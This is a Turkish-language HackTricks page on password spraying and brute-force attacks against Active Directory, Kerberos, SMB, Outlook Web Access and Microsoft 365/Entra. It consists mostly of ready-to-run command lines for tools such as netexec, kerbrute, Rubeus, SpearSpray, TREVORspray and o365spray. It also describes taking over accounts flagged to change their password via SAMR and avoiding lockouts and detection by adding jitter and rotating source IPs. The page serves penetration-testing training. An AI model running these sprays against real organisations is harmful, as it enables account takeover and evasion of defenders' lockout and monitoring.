# <span class="translation-source-anchor" id="password-spraying--brute-force"></span>Parola Püskürtme / Kaba Kuvvet

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="password-spraying"></span>**Parola Püskürtme**

Birkaç **geçerli kullanıcı adı** bulduktan sonra, keşfedilen kullanıcıların her birinde en **yaygın parolaları** deneyebilirsiniz (ortamın parola politikasını göz önünde bulundurun).\
**Varsayılan olarak** **minimum** **parola** **uzunluğu** **7**'dir.

Yaygın kullanıcı adları listeleri de işe yarayabilir: [https://github.com/insidetrust/statistically-likely-usernames](https://github.com/insidetrust/statistically-likely-usernames)

Birkaç yanlış parola denerseniz **bazı hesapları kilitleyebileceğinizi unutmayın** (varsayılan olarak 10'dan fazla denemede).

### <span class="translation-source-anchor" id="get-password-policy"></span>Parola politikasını öğrenme

Kullanıcı kimlik bilgilerine veya bir etki alanı kullanıcısı olarak kabuk erişimine sahipseniz, **parola politikasını şu şekilde öğrenebilirsiniz**:

```bash
# From Linux
crackmapexec <IP> -u 'user' -p 'password' --pass-pol

enum4linux -u 'username' -p 'password' -P <IP>

rpcclient -U "" -N 10.10.10.10;
rpcclient $>querydominfo

ldapsearch -h 10.10.10.10 -x -b "DC=DOMAIN_NAME,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength

# From Windows
net accounts

(Get-DomainPolicy)."SystemAccess" #From powerview
```

### <span class="translation-source-anchor" id="exploitation-from-linux-or-all"></span>Linux'tan (veya hepsinden) yararlanma

- **crackmapexec:** kullanarak

```bash
crackmapexec smb <IP> -u users.txt -p passwords.txt
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

- SMB/WinRM üzerinden hedefli, düşük gürültülü parola püskürtme için **NetExec'i (CME'nin halefi)** kullanma:

```bash
# Optional: generate a hosts entry to ensure Kerberos FQDN resolution
netexec smb <DC_IP> --generate-hosts-file hosts && cat hosts /etc/hosts | sudo sponge /etc/hosts

# Spray a single candidate password against harvested users over SMB
netexec smb <DC_FQDN> -u users.txt -p 'Password123!' \
  --continue-on-success --no-bruteforce --shares

# Validate a hit over WinRM (or use SMB exec methods)
netexec winrm <DC_FQDN> -u <username> -p 'Password123!' -x "whoami"

# Tip: sync your clock before Kerberos-based auth to avoid skew issues
sudo ntpdate <DC_FQDN>
```

- [**kerbrute**](https://github.com/ropnop/kerbrute) kullanarak (Go)

```bash
# Password Spraying
./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com [--dc 10.10.10.10] domain_users.txt Password123
# Brute-Force
./kerbrute_linux_amd64 bruteuser -d lab.ropnop.com [--dc 10.10.10.10] passwords.lst thoffman
```

- [**spray**](https://github.com/Greenwolf/Spray) _**(hesap kilitlenmesini önlemek için deneme sayısını belirtebilirsiniz):**_<sup>[[3]](#references)</sup>

```bash
spray.sh -smb <targetIP> <usernameList> <passwordList> <AttemptsPerLockoutPeriod> <LockoutPeriodInMinutes> <DOMAIN>
```

- [**kerbrute**](https://github.com/TarlogicSecurity/kerbrute) kullanarak (python) - ÖNERİLMEZ, BAZEN ÇALIŞMIYOR<sup>[[2]](#references)</sup>

```bash
python kerbrute.py -domain jurassic.park -users users.txt -passwords passwords.txt -outputfile jurassic_passwords.txt
python kerbrute.py -domain jurassic.park -users users.txt -password Password123 -outputfile jurassic_passwords.txt
```

- **Metasploit**'in `scanner/smb/smb_login` modülüyle:

![Parola Püskürtme - Kaba Kuvvet: Metasploit'in scanner/smb/smb login modülüyle](<../../images/image (745).png>)

- **rpcclient** kullanarak:<sup>[[6]](#references)</sup>

```bash
# https://www.blackhillsinfosec.com/password-spraying-other-fun-with-rpcclient/
for u in $(cat users.txt); do
    rpcclient -U "$u%Welcome1" -c "getusername;quit" 10.10.10.10 | grep Authority;
done
```

#### <span class="translation-source-anchor" id="from-windows"></span>Windows'tan

- Kaba kuvvet modülüne sahip [Rubeus](https://github.com/Zer1t0/Rubeus) sürümüyle:

```bash
# with a list of users
.\Rubeus.exe brute /users:<users_file> /passwords:<passwords_file> /domain:<domain_name> /outfile:<output_file>

# check passwords for all users in current domain
.\Rubeus.exe brute /passwords:<passwords_file> /outfile:<output_file>
```

- [**Invoke-DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray/blob/master/DomainPasswordSpray.ps1) ile (varsayılan olarak etki alanındaki kullanıcılardan bir liste oluşturabilir, etki alanının parola politikasını öğrenebilir ve deneme sayısını bu politikaya göre sınırlayabilir):<sup>[[4]](#references)</sup>

```bash
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

- [**Invoke-SprayEmptyPassword.ps1**](https://github.com/S3cur3Th1sSh1t/Creds/blob/master/PowershellScripts/Invoke-SprayEmptyPassword.ps1) ile

```
Invoke-SprayEmptyPassword
```

### <span class="translation-source-anchor" id="identify-and-take-over-password-must-change-at-next-logon-accounts-samr"></span>"Bir sonraki oturum açmada parola değiştirilmeli" hesaplarını belirleme ve ele geçirme (SAMR)

Düşük gürültülü bir teknik, zararsız/boş bir parola püskürtmek ve STATUS_PASSWORD_MUST_CHANGE döndüren hesapları yakalamaktır. Bu, parolanın zorla süresinin dolduğunu ve eski parola bilinmeden değiştirilebileceğini gösterir.<sup>[[9]](#references)[[10]](#references)</sup>

Workflow:
- Hedef listesini oluşturmak için kullanıcıları numaralandırın (SAMR üzerinden RID kaba kuvveti):

{{#ref}}
../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md
{{#endref}}

```bash
# NetExec (null/guest) + RID brute to harvest users
netexec smb <dc_fqdn> -u '' -p '' --rid-brute | awk -F'\\\\| ' '/SidTypeUser/ {print $3}' > users.txt
```

- Boş bir parola deneyin ve sonraki oturum açmada parola değiştirmesi gereken hesapları yakalamak için başarılı sonuçlarda devam edin:

```bash
# Will show valid, lockout, and STATUS_PASSWORD_MUST_CHANGE among results
netexec smb <DC.FQDN> -u users.txt -p '' --continue-on-success
```

- Her başarılı sonuç için, NetExec’in modülünü kullanarak parolayı SAMR üzerinden değiştirin ("değiştirmesi gerekiyor" ayarı etkin olduğunda eski parola gerekmez):

```bash
# Strong complexity to satisfy policy
env NEWPASS='P@ssw0rd!2025#' ; \
netexec smb <DC.FQDN> -u <User> -p '' -M change-password -o NEWPASS="$NEWPASS"

# Validate and retrieve domain password policy with the new creds
netexec smb <DC.FQDN> -u <User> -p "$NEWPASS" --pass-pol
```

İşleyişe ilişkin notlar:
- Kerberos tabanlı işlemlerden önce ana makinenizin saatinin DC ile eşitlendiğinden emin olun: `sudo ntpdate <dc_fqdn>`.
- Bazı modüllerde (ör. RDP/WinRM) (Pwn3d!) olmadan görülen bir [+], kimlik bilgilerinin geçerli olduğu ancak hesabın etkileşimli oturum açma haklarına sahip olmadığı anlamına gelir.

## <span class="translation-source-anchor" id="brute-force"></span>Kaba Kuvvet

```bash
legba kerberos --target 127.0.0.1 --username admin --password wordlists/passwords.txt --kerberos-realm example.org
```

### <span class="translation-source-anchor" id="kerberos-pre-auth-spraying-with-ldap-targeting-and-pso-aware-throttling-spearspray"></span>LDAP hedefleme ve PSO duyarlı hız sınırlamasıyla Kerberos ön kimlik doğrulama parola püskürtmesi (SpearSpray)

Kerberos ön kimlik doğrulamasına dayalı parola püskürtme, SMB/NTLM/LDAP bağlama girişimlerine kıyasla daha az iz bırakır ve AD hesap kilitleme ilkeleriyle daha uyumludur. SpearSpray; LDAP güdümlü hedeflemeyi, bir örüntü motorunu ve ilke farkındalığını (etki alanı ilkesi + PSO’lar + badPwdCount tamponu) bir araya getirerek hassas ve güvenli parola püskürtmesi yapar. Ayrıca, BloodHound yol analizi için ele geçirilmiş sorumluları Neo4j’de etiketleyebilir.<sup>[[1]](#references)</sup>

Temel fikirler:
- Sayfalama ve LDAPS desteğiyle, isteğe bağlı olarak özel LDAP filtreleri kullanarak LDAP üzerinden kullanıcı keşfi.
- Kullanıcıların kilitlenmesini önlemek için yapılandırılabilir bir deneme tamponu (eşik) bırakmaya yönelik etki alanı kilitleme ilkesi + PSO duyarlı filtreleme.
- Hızlı gssapi bağlamalarını kullanarak Kerberos ön kimlik doğrulamasını doğrulama (DC’lerde 4625 yerine 4768/4771 olaylarını oluşturur).
- Her kullanıcının pwdLastSet değerinden türetilen adlar ve zamansal değerler gibi değişkenleri kullanan, örüntü tabanlı ve kullanıcı başına parola oluşturma.
- İş parçacıkları, jitter ve saniye başına azami istek sayısıyla aktarım hızını kontrol etme.
- BloodHound için sahip olunan kullanıcıları işaretlemeye yönelik isteğe bağlı Neo4j entegrasyonu.

Temel kullanım ve keşif:

```bash
# List available pattern variables
spearspray -l

# Basic run (LDAP bind over TCP/389)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local

# LDAPS (TCP/636)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local --ssl
```

Hedefleme ve örüntü denetimi:

```bash
# Custom LDAP filter (e.g., target specific OU/attributes)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local \
  -q "(&(objectCategory=person)(objectClass=user)(department=IT))"

# Use separators/suffixes and an org token consumed by patterns via {separator}/{suffix}/{extra}
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -sep @-_ -suf !? -x ACME
```

Gizlilik ve güvenlik denetimleri:

```bash
# Control concurrency, add jitter, and cap request rate
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -t 5 -j 3,5 --max-rps 10

# Leave N attempts in reserve before lockout (default threshold: 2)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -thr 2
```

Neo4j/BloodHound zenginleştirmesi:

```bash
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -nu neo4j -np bloodhound --uri bolt://localhost:7687
```

Örüntü sistemine genel bakış (patterns.txt):

```text
# Example templates consuming per-user attributes and temporal context
{name}{separator}{year}{suffix}
{month_en}{separator}{short_year}{suffix}
{season_en}{separator}{year}{suffix}
{samaccountname}
{extra}{separator}{year}{suffix}
```

Kullanılabilir değişkenler:
- {name}, {samaccountname}
- Her kullanıcının pwdLastSet (veya whenCreated) değerinden zamansal bilgiler: {year}, {short_year}, {month_number}, {month_en}, {season_en}
- Birleştirme yardımcıları ve kuruluş belirteci: {separator}, {suffix}, {extra}

İşleyişe ilişkin notlar:
- En yetkili badPwdCount ve ilke bilgilerini okumak için -dc ile PDC emülatörünü sorgulamayı tercih edin.
- badPwdCount sıfırlamaları, gözlem penceresinden sonraki denemede gerçekleşir; güvende kalmak için eşiği ve zamanlamayı dikkate alın.
- Kerberos ön kimlik doğrulama denemeleri, DC telemetrisinde 4768/4771 olarak görünür; fark edilmemek için rastgele gecikme ve hız sınırlaması kullanın.

> İpucu: SpearSpray’in varsayılan LDAP sayfa boyutu 200’dür; gerektiğinde -lps ile ayarlayın.

## <span class="translation-source-anchor" id="outlook-web-access"></span>Outlook Web Erişimi

Outlook’a **parola püskürtmek** için çeşitli araçlar vardır.

- [MSF Owa_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_login/) ile
- [MSF Owa_ews_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_ews_login/) ile
- [Ruler](https://github.com/sensepost/ruler) ile (güvenilir!)<sup>[[5]](#references)</sup>
- [DomainPasswordSpray](https://github.com/dafthack/DomainPasswordSpray) ile (Powershell)
- [MailSniper](https://github.com/dafthack/MailSniper) ile (Powershell)

Bu araçlardan herhangi birini kullanmak için bir kullanıcı listesine ve püskürtülecek bir parolaya / küçük bir parola listesine ihtiyacınız vardır.

```bash
./ruler-linux64 --domain reel2.htb -k brute --users users.txt --passwords passwords.txt --delay 0 --verbose
    [x] Failed: larsson:Summer2020
    [x] Failed: cube0x0:Summer2020
    [x] Failed: a.admin:Summer2020
    [x] Failed: c.cube:Summer2020
    [+] Success: s.svensson:Summer2020
```

## <span class="translation-source-anchor" id="microsoft-365--entra-id"></span>Microsoft 365 / Entra Kimliği

Buluta parola püskürtmeden önce, kiracının **yönetilen**, **federe** veya **karma** olup olmadığını belirleyin; çünkü uç nokta ve hesap kilitleme davranışı şirket içi AD’den farklı olabilir. Microsoft Entra’da **Akıllı Kilitleme** , yinelenen parola tahminlerinin kilitleme bütçesini tüketme biçimini değiştirir:<sup>[[7]](#references)</sup>

- **Aynı yanlış parolayı** tekrarlamak kilitleme sayacını artırmaya devam etmez, ancak **yeni aday parolaları** denemek artırır.
- **Tanıdık** ve **tanıdık olmayan** konumların **ayrı** sayaçları vardır.
- **Geçişli kimlik doğrulaması (PTA)** kullanan kiracılar, hatalı parola karması takibinden yararlanamaz; bu nedenle onları klasik hesap kilitlemesine duyarlı hedefler gibi değerlendirin.

Uygulamada, her turda **tek bir parola** püskürtün, turlar arasında yeterli süre bırakın ve tahminleri göndermeden önce kiracının gerçek kimlik doğrulama akışını keşfedebilen araçları tercih edin.

- [**TREVORspray**](https://github.com/blacklanternsecurity/TREVORspray) ile kiracıyı keşfedebilir, `token_endpoint` değerini bulabilir, `msol`/`adfs`/`owa`/`okta` için parola püskürtebilir ve trafiği birden fazla çıkış IP’si üzerinden yönlendirebilirsiniz:

```bash
# Enumerate tenant info, autodiscover, and the token endpoint
trevorspray --recon corp.com

# Spray against the discovered token endpoint with delay/jitter
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --delay 5 --jitter 3 --lockout-delay 60

# Round-robin between multiple SSH egress points
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --ssh root@1.2.3.4 root@4.3.2.1 --delay 5
```

- [**Spray365**](https://github.com/MarkoH17/Spray365) ile devam ettirilebilir bir **yürütme planı** oluşturabilir, kimlik doğrulama sırasını rastgeleleştirebilir ve kilitleme penceresinin dışında kalmak için **kullanıcı başına minimum gecikme** uygulayabilirsiniz:

```bash
# Generate a plan with shuffled auth order and a per-user minimum delay
python3 spray365.py generate normal -ep plan.s365 -d corp.com \
  -u users.txt -pf passwords.txt --delay 30 -mD 1800 \
  -S -rUA

# Execute the plan and abort after observing several lockouts
python3 spray365.py spray -ep plan.s365 -l 5
```

- [**o365spray**](https://github.com/0xZDH/o365spray) ile kiracıyı doğrulayabilir, `onedrive` gibi modüllerle kullanıcıları listeleyebilir ve kilitlenme penceresi başına kullanıcı başına **tek deneme** sınırını korurken `oauth2` veya `adfs` üzerinden parola püskürtme yapabilirsiniz. Zaten bir FireProx API'niz varsa, kaynak IP'leri dağıtmak için `--proxy-url` ile belirtin:

```bash
o365spray --validate --domain corp.com
o365spray --enum -U users.txt --domain corp.com --enum-module onedrive
o365spray --spray -U valid.txt -P passwords.txt --count 1 --lockout 15 --domain corp.com
```

Operatörlerin güncel taktikleri de **dağıtık bulut üzerinden parola püskürtme** yöntemine yöneldi. [**TeamFiltration**](https://github.com/Flangvik/TeamFiltration); zaman aralıklarını, parola karıştırmayı, ADFS/M365 üzerinden parola püskürtmeyi ve kimlik doğrulama sonrası otomatik veri sızdırmayı destekler. Gerçek dünyadaki güncel saldırılarda, parola püskürtme dalgalarını farklı kaynak coğrafyalara yaymak için **Microsoft Teams API** üzerinden hesap numaralandırma ve **AWS bölge rotasyonu** da kullanıldı.<sup>[[8]](#references)</sup>

## Google

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)

## Okta

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)
- [https://github.com/Rhynorater/Okta-Password-Sprayer](https://github.com/Rhynorater/Okta-Password-Sprayer)
- [https://github.com/knavesec/CredMaster](https://github.com/knavesec/CredMaster)

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [SpearSpray – Kullanıcı İstihbaratıyla Active Directory Parola Püskürtmenizi Geliştirin](https://github.com/sikumy/spearspray)
- [2] [TarlogicSecurity/kerbrute – Impacket (Python) ile Kerberos kaba kuvvet saldırısı](https://github.com/TarlogicSecurity/kerbrute)
- [3] [Spray – Active Directory Kimlik Bilgileri için Parola Püskürtme Aracı](https://github.com/Greenwolf/Spray)
- [4] [Active Directory'de Parola Püskürtme](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/active-directory-password-spraying)
- [5] [Outlook Web Access'te Parola Püskürtme: Uzaktan Kabuk](https://www.ired.team/offensive-security/initial-access/password-spraying-outlook-web-access-remote-shell)
- [6] [RPCCLIENT ile Parola Püskürtme ve Diğer Eğlenceler](https://www.blackhillsinfosec.com/?p=5296)
- [7] [Microsoft Entra akıllı kilitleme](https://learn.microsoft.com/en-us/entra/identity/authentication/howto-password-smart-lockout)
- [8] [Proofpoint: Saldırganlar TeamFiltration'ı Devreye Sokuyor: Hesap Ele Geçirme Kampanyası](https://www.proofpoint.com/us/blog/threat-insight/attackers-unleash-teamfiltration-account-takeover-campaign)
- [9] [HTB Sendai – 0xdf: parola püskürtmeden gMSA'ya, oradan DA/SYSTEM'e](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [10] [HTB: Baby — Anonim LDAP → Parola Püskürtme → SeBackupPrivilege → Etki Alanı Yöneticisi](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)

{{#include ../../banners/hacktricks-training.md}}
